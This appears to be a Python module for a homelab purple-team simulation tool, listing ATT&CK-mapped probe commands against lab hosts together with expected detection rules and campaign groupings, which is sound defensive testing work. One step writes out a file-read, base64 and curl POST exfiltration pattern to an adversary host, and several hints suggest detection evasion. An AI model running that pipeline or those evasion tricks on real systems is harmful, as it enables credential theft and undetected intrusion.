"""Allowlisted, non-destructive PurpleForge BAS technique catalog & campaign definitions."""

from __future__ import annotations

from purpleforge.contracts import PurpleCampaignSpec, PurpleTechniqueSpec

PURPLE_TECHNIQUES: dict[str, PurpleTechniqueSpec] = {
    "ad_ldap_recon": PurpleTechniqueSpec(
        step_id="ad_ldap_recon",
        technique_id="T1087.002",
        tactic="Discovery",
        name="AD LDAP / BloodHound RootDSE Enumeration",
        description="Safe read-only LDAP RootDSE query from purple-01 to win-dc01 (port 389).",
        target_host="win-dc01",
        executor="purple_ssh",
        command=(
            "ldapsearch -x -H ldap://10.66.66.10 -o nettimeout=5 -s base -b '' "
            "namingContexts defaultNamingContext 2>&1 | head -n 12"
        ),
        expected_rule_substrings=[
            "LDAP Active Directory Enumeration",
            "BloodHound",
        ],
        expected_suricata_sids=[9100006],
        expected_telemetry_terms=["10.66.66.10", "389", "9100006"],
        verify_window_sec=35,
        safety_note="Read-only anonymous RootDSE LDAP query; modifies nothing in AD.",
        why_it_works="Domain discovery begins by querying LDAP RootDSE (TCP 389) to discover defaultNamingContext, domain controllers, and forest topology before deeper BloodHound/ACL enumeration.",
        detection_hint="Check Elastic logs-suricata.eve-* (event_type:ldap) and win-dc01 Security Event 4662 / Directory Service Access. Evasion test: try LDAPS (636) or throttle query cadence below the Suricata burst threshold.",
    ),
    "adcs_web_probe": PurpleTechniqueSpec(
        step_id="adcs_web_probe",
        technique_id="T1649",
        tactic="Credential Access",
        name="AD CS Web Enrollment (/certsrv/) ESC8 Probe",
        description="Read-only HTTP HEAD probe from purple-01 to win-dc01 AD CS Web Enrollment endpoint.",
        target_host="win-dc01",
        executor="purple_ssh",
        command="curl -sS -m 5 -I http://10.66.66.10/certsrv/ 2>&1 | head -n 8 || true",
        expected_rule_substrings=[
            "AD CS Web Enrollment",
            "AD CS",
        ],
        expected_suricata_sids=[9100004],
        expected_telemetry_terms=["certsrv", "9100004", "10.66.66.10"],
        verify_window_sec=35,
        safety_note="Single read-only HTTP HEAD request; does not enroll or issue certificates.",
        why_it_works="AD CS Web Enrollment (/certsrv/) over HTTP without EPA allows NTLM relay attacks (ESC8) to request domain-admin or DC authentication certificates.",
        detection_hint="Inspect Suricata HTTP URI logs (/certsrv), Arkime PCAP HTTP headers (WWW-Authenticate: NTLM), and win-dc01 IIS / AD CS Event IDs 4886 & 4887.",
    ),
    "kerberos_tgs_probe": PurpleTechniqueSpec(
        step_id="kerberos_tgs_probe",
        technique_id="T1558.003",
        tactic="Credential Access",
        name="Kerberos KDC Ticket Probe (Port 88)",
        description="Non-destructive Kerberos KDC TCP/ASN.1 handshake probe from purple-01 to win-dc01.",
        target_host="win-dc01",
        executor="purple_ssh",
        command=(
            "python3 -c \"import socket; s=socket.create_connection(('10.66.66.10',88),3); "
            "s.close(); print('kdc_reachable=true')\""
        ),
        expected_rule_substrings=[
            "Kerberos Ticket Request",
            "Kerberoasting",
        ],
        expected_suricata_sids=[9100005],
        expected_telemetry_terms=["10.66.66.10", "9100005", "88"],
        verify_window_sec=35,
        safety_note="TCP handshake probe only; requests no credentials and locks no accounts.",
        why_it_works="Kerberoasting requests TGS service tickets (Event 4769) encrypted with RC4-HMAC (0x17) for domain service accounts with SPNs so their password hashes can be audited offline.",
        detection_hint="Look for win-dc01 Security Event 4769 with TicketEncryptionType=0x17 and Suricata krb5.ticket_encryption:weak (SID 9100005). Evasion stretch: request AES256 (0x12) tickets and detect by anomalous TGS volume per user.",
    ),
    "winrm_lateral_probe": PurpleTechniqueSpec(
        step_id="winrm_lateral_probe",
        technique_id="T1021.006",
        tactic="Lateral Movement",
        name="WinRM Remote Management Lateral Probe",
        description="Safe TCP/HTTP probe from purple-01 to win-ws01 WinRM endpoint (port 5985).",
        target_host="win-ws01",
        executor="purple_ssh",
        command=(
            "curl -sS -m 5 -i -X POST http://10.66.66.11:5985/wsman "
            "-H 'Content-Type: application/soap+xml' -d '' 2>&1 | head -n 6 || true"
        ),
        expected_rule_substrings=[
            "Adversary WinRM Lateral Connection Attempt",
            "WinRM Lateral Movement",
        ],
        expected_suricata_sids=[9100003],
        expected_telemetry_terms=["5985", "9100003", "10.66.66.11"],
        verify_window_sec=35,
        safety_note="Unauthenticated WinRM handshake check; executes no remote commands.",
        why_it_works="WinRM (TCP 5985 /wsman) spawns remote shells under wsmprovhost.exe, making parent-child process lineage (wsmprovhost.exe -> cmd/powershell) a high-fidelity lateral movement signal.",
        detection_hint="Correlate win-ws01 Microsoft-Windows-WinRM/Operational (EID 6/91/169), Sysmon EID 1 (parent=wsmprovhost.exe), and Suricata HTTP POST /wsman (SID 9100003).",
    ),
    "smb_admin_share_probe": PurpleTechniqueSpec(
        step_id="smb_admin_share_probe",
        technique_id="T1021.002",
        tactic="Lateral Movement",
        name="SMB Admin Share (ADMIN$) Reconnaissance Probe",
        description="Read-only SMB probe from purple-01 targeting win-ws01 port 445.",
        target_host="win-ws01",
        executor="purple_ssh",
        command=(
            "python3 -c \"import socket; s=socket.create_connection(('10.66.66.11',445),3); "
            "s.sendall(b'\\x00\\x00\\x00\\x20SMB_PURPLE_PROBE\\\\\\x00A\\x00D\\x00M\\x00I\\x00N\\x00$\\x00'); "
            "s.close(); print('smb_probe_sent=true')\""
        ),
        expected_rule_substrings=[
            "SMB Admin Share",
            "Pass-the-Hash",
        ],
        expected_suricata_sids=[9100007],
        expected_telemetry_terms=["445", "9100007", "10.66.66.11"],
        verify_window_sec=35,
        safety_note="Non-destructive SMB packet probe; performs no authentication or writes.",
        why_it_works="Lateral execution tools connect to ADMIN$/IPC$ over SMB (TCP 445) to create remote services or named pipes (svcctl/atsvc/PSEXESVC).",
        detection_hint="Inspect win-ws01 Security 5140/5145, Microsoft-Windows-NTLM/Operational (8001-8004), Sysmon EID 17/18 (Named Pipes), and Suricata SMB SIDs 9100007/9100009.",
    ),
    "linux_secret_exfil_canary": PurpleTechniqueSpec(
        step_id="linux_secret_exfil_canary",
        technique_id="T1552.001",
        tactic="Credential Access",
        name="Linux .env Credential Read & HTTP Egress Canary",
        description=(
            "Creates an ephemeral dummy /tmp/.soc_purple_<id>.env canary on lin-srv01, simulates "
            "base64+curl egress toward purple-01:18080, and immediately deletes the canary file."
        ),
        target_host="lin-srv01",
        executor="lin_ssh",
        command=(
            "CANARY=/tmp/.soc_purple_{run_id}.env && "
            "printf 'SOC_PURPLE_CANARY={run_id}\\n' > \"$CANARY\" && "
            "bash -c \"cat $CANARY | base64 | curl -s -m 3 -X POST -d @- "
            "http://10.66.66.50:18080/purple/{run_id} || true\" && "
            "echo 'exfil_canary_sent=true'"
        ),
        cleanup_command="rm -f /tmp/.soc_purple_{run_id}.env",
        expected_rule_substrings=[
            "Linux Sensitive Credential File Read Followed by Egress Tool",
            "Linux Endpoint Exfiltration/C2 Beacon",
            "Range Endpoint HTTP Egress to Adversary Host purple-01",
        ],
        expected_suricata_sids=[9100002, 9100008],
        expected_telemetry_terms=["soc_purple_", "18080", "9100008"],
        expected_bus_mitre=["T1552.001", "T1048"],
        grr_auto_triage_host="lin-srv01",
        verify_window_sec=45,
        safety_note="Uses dummy /tmp canary only (never real secrets) and deletes it in finally.",
        why_it_works="Post-exploitation on Linux app servers often reads .env or credential files and pipes base64 output directly to curl/nc egress to avoid touching disk.",
        detection_hint="Correlate lin-srv01 Cilium Tetragon eBPF (logs-tetragon.events-*), Elastic Defend process events, auditd watches, soc-detector-bus provenance verdicts, and Suricata SID 9100002/9100008.",
    ),
    "linux_cron_persistence_canary": PurpleTechniqueSpec(
        step_id="linux_cron_persistence_canary",
        technique_id="T1053.003",
        tactic="Persistence",
        name="Linux Cron Persistence Command-Line Canary",
        description=(
            "Simulates a cron-persistence shell pattern referencing /etc/cron.d/ into an ephemeral "
            "/tmp file on lin-srv01 (never touches real /etc/cron.d/) and cleans up immediately."
        ),
        target_host="lin-srv01",
        executor="lin_ssh",
        command=(
            "bash -c 'echo \"# purple-canary-{run_id} /etc/cron.d/noop\" > "
            "/tmp/.soc_cron_canary_{run_id}' && echo 'cron_canary_ok=true'"
        ),
        cleanup_command="rm -f /tmp/.soc_cron_canary_{run_id}",
        expected_rule_substrings=[
            "Linux Cron Job or SSH Authorized Keys Persistence Modification",
        ],
        expected_suricata_sids=[],
        expected_telemetry_terms=["soc_cron_canary_", "/etc/cron.d/noop"],
        grr_auto_triage_host="lin-srv01",
        verify_window_sec=45,
        safety_note="Writes only to /tmp/.soc_cron_canary_* (never real /etc/cron.d/) and deletes immediately.",
        why_it_works="Cron entries in /etc/cron.d/ or SSH authorized_keys provide durable root/user persistence across reboots on Linux hosts.",
        detection_hint="Inspect lin-srv01 Tetragon eBPF process_exec, auditd key soc_cron_persist, and Sigma rule 12_linux_ssh_cron_persistence.yml.",
    ),
    "win_dns_sysmon_canary": PurpleTechniqueSpec(
        step_id="win_dns_sysmon_canary",
        technique_id="T1071.004",
        tactic="Command and Control",
        name="Windows DNS / WinRM Telemetry Health Canary",
        description="Safe read-only DNS resolution & WinRM operational check verifying Windows Sysmon EID 22 and PowerShell 4104 pipelines.",
        target_host="win-ws01",
        executor="purple_ssh",
        command=(
            "curl -sS -m 5 -i -X POST http://10.66.66.11:5985/wsman "
            "-H 'Content-Type: application/soap+xml' -H 'User-Agent: PurpleForge-Canary-{run_id}' -d '' 2>&1 | head -n 4 || true"
        ),
        expected_rule_substrings=[
            "WinRM /wsman",
            "WinRM Lateral",
        ],
        expected_suricata_sids=[9100003],
        expected_telemetry_terms=["5985", "10.66.66.11", "wsman"],
        verify_window_sec=35,
        safety_note="Read-only HTTP probe verifying Windows network/WinRM telemetry parity.",
        why_it_works="Verifies end-to-end correlation between Suricata HTTP/WinRM inspection, Arkime PCAP capture, and Windows endpoint logs.",
        detection_hint="Pivot in Arkime PCAP (ip==10.66.66.11 && port==5985) and Kibana logs-windows.winrm_operational-*.",
    ),
}

PURPLE_CAMPAIGNS: dict[str, PurpleCampaignSpec] = {
    "quick_smoke": PurpleCampaignSpec(
        campaign_id="quick_smoke",
        name="Quick SOC Smoke Validation (4 Techniques)",
        description="Fast end-to-end validation across AD Discovery, AD CS ESC8, WinRM Lateral, and Linux Secret Exfil.",
        step_ids=[
            "ad_ldap_recon",
            "adcs_web_probe",
            "winrm_lateral_probe",
            "linux_secret_exfil_canary",
        ],
    ),
    "ad_killchain_safe": PurpleCampaignSpec(
        campaign_id="ad_killchain_safe",
        name="Nov-28 Active Directory Kill-Chain Safe (5 Techniques)",
        description="Validates Discovery, AD CS ESC8, Kerberos KDC, WinRM Lateral, and SMB Admin Share detections.",
        step_ids=[
            "ad_ldap_recon",
            "adcs_web_probe",
            "kerberos_tgs_probe",
            "winrm_lateral_probe",
            "smb_admin_share_probe",
        ],
    ),
    "linux_ebpf_exfil": PurpleCampaignSpec(
        campaign_id="linux_ebpf_exfil",
        name="Linux Endpoint Exfiltration & Persistence (2 Techniques)",
        description="Validates Elastic Defend EDR, Tetragon eBPF, Sigma EQL, Suricata C2, and GRR DFIR hooks on lin-srv01.",
        step_ids=[
            "linux_secret_exfil_canary",
            "linux_cron_persistence_canary",
        ],
    ),
    "windows_behavioral": PurpleCampaignSpec(
        campaign_id="windows_behavioral",
        name="Windows & AD Behavioral Telemetry Suite (6 Techniques)",
        description="Validates AD Discovery, AD CS ESC8, Kerberos, WinRM, SMB Admin Share, and DNS/WinRM PCAP correlation.",
        step_ids=[
            "ad_ldap_recon",
            "adcs_web_probe",
            "kerberos_tgs_probe",
            "winrm_lateral_probe",
            "smb_admin_share_probe",
            "win_dns_sysmon_canary",
        ],
    ),
    "full_soc_validation": PurpleCampaignSpec(
        campaign_id="full_soc_validation",
        name="Full Homelab SOC ATT&CK Validation (7 Techniques)",
        description="Comprehensive non-destructive validation across all AD, Network IDS, and Linux telemetry layers.",
        step_ids=[
            "ad_ldap_recon",
            "adcs_web_probe",
            "kerberos_tgs_probe",
            "winrm_lateral_probe",
            "smb_admin_share_probe",
            "linux_secret_exfil_canary",
            "linux_cron_persistence_canary",
        ],
    ),
}


def resolve_campaign_steps(
    campaign_id: str | None = None,
    step_ids: list[str] | None = None,
) -> tuple[str, str, list[PurpleTechniqueSpec]]:
    """Resolve an allowlisted campaign or explicit step list into validated PurpleTechniqueSpec objects."""
    if step_ids:
        resolved: list[PurpleTechniqueSpec] = []
        for sid in step_ids:
            key = sid.strip()
            if key not in PURPLE_TECHNIQUES:
                raise ValueError(
                    f"Unknown or non-allowlisted PurpleForge technique step: {key!r}. "
                    f"Allowed: {', '.join(sorted(PURPLE_TECHNIQUES))}"
                )
            resolved.append(PURPLE_TECHNIQUES[key])
        return "custom", f"Custom Validation ({len(resolved)} techniques)", resolved

    cid = (campaign_id or "quick_smoke").strip()
    if cid not in PURPLE_CAMPAIGNS:
        raise ValueError(
            f"Unknown PurpleForge campaign: {cid!r}. "
            f"Allowed: {', '.join(sorted(PURPLE_CAMPAIGNS))}"
        )
    camp = PURPLE_CAMPAIGNS[cid]
    return camp.campaign_id, camp.name, [PURPLE_TECHNIQUES[s] for s in camp.step_ids]
